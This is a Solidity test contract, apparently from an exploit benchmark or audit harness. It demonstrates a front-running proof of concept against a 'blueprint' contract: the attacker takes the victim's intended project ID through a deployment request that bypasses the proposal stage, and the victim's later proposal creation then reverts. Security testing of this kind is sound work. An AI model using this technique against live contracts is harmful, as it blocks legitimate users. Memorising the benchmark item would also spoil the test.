// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Probe before: victim legitimately creates a project + proposal
        bytes memory dataBefore = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            keccak256("victim-before"), "proposal", "url"
        );
        vm.prank(victim);
        bool okBefore = _probe("createProject", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker front-runs victim's intended projectId with a deployment
        // request, bypassing the proposal stage entirely.
        bytes32 pidVictim = keccak256("victim-project");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pidVictim, "proposal", "url");

        // Probe after: victim's fresh project+proposal creation now reverts
        bytes memory dataAfter = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidVictim, "proposal", "url"
        );
        vm.prank(victim);
        bool okAfter = _probe("createProject", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should fail");
    }
}
